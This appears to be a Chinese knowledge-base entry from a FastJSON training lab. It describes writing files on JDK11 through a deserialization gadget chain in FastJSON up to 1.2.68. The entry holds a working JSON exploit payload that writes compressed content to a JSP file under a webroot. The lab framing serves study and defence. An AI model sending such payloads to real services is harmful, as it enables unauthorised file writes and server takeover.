---
id: v168-write-jdk11
title: JDK11 写文件（MarshalOutputStream，无额外依赖）
category: FastJSON <=1.2.68 文件读写
navLabel: JDK11写文件
navOrder: 18
learnOrder: 32
difficulty: 入门
affected: 原始场景
scenario: v168-write-jdk11
businessEndpoint: /api/parse
businessField: prefs
summary: 知识库 1268-jkd11-writefile 记录：Fastjson 高版本写文件通常依赖环境组合，但 JDK11 下可使用 MarshalOutputStream + InflaterOutputStream + FileOutput
source: 1.0.0
versions: <=1.2.68
jdks: 11
---

# JDK11 写文件（MarshalOutputStream，无额外依赖）

## 概述
知识库 1268-jkd11-writefile 记录：Fastjson 高版本写文件通常依赖环境组合，但 JDK11 下可使用 MarshalOutputStream + InflaterOutputStream + FileOutputStream 链，无需 Commons-IO。数据需 zlib 压缩后 base64 编码，limit 需要按实际压缩数据校准。

## 场景信息
- 影响范围：1.2.57~1.2.68（知识库）
- JDK：11
- 依赖：无额外依赖
- 靶场验证：1.2.68 / JDK11 已通过

## 复现步骤
1. 阅读上方原理与场景信息；
2. 在右侧业务场景或专家模式（/api/parse）发送下方 Payload；
3. 观察验证面板（业务响应 / 产物 / beacon / 命令输出）。

## Payload（原始场景）
```json
{
  "@type":"java.lang.AutoCloseable",
  "@type":"sun.rmi.server.MarshalOutputStream",
  "out":{
    "@type":"java.util.zip.InflaterOutputStream",
    "out":{
      "@type":"java.io.FileOutputStream",
      "file":"poc-temp/webroot/jsp-safe/hello-jdk11-safe.jsp",
      "append":false
    },
    "infl":{
      "input":{
        "array":"eJyzUdXVdXMMDvEK9veL93LxNjSM9woOiA9wDAp2jQ8I8ndy1dVVtbNRtVVQwqIsPMgzxDXew9XHx19JQdWOCwBKXhUS",
        "limit":69
      }
    },
    "bufLen":1048576
  },
  "protocolVersion":1
}
```

## 说明
本篇由 1.0.0 原项目场景「JDK11 写文件（MarshalOutputStream，无额外依赖）」全量导入，保证知识条目完整；详细链级跟踪可在后续版本继续深化。

## 来源
- FastJSON 靶场 1.0.0 场景：`v168-write-jdk11`
- 默认端点：`/api/parse`
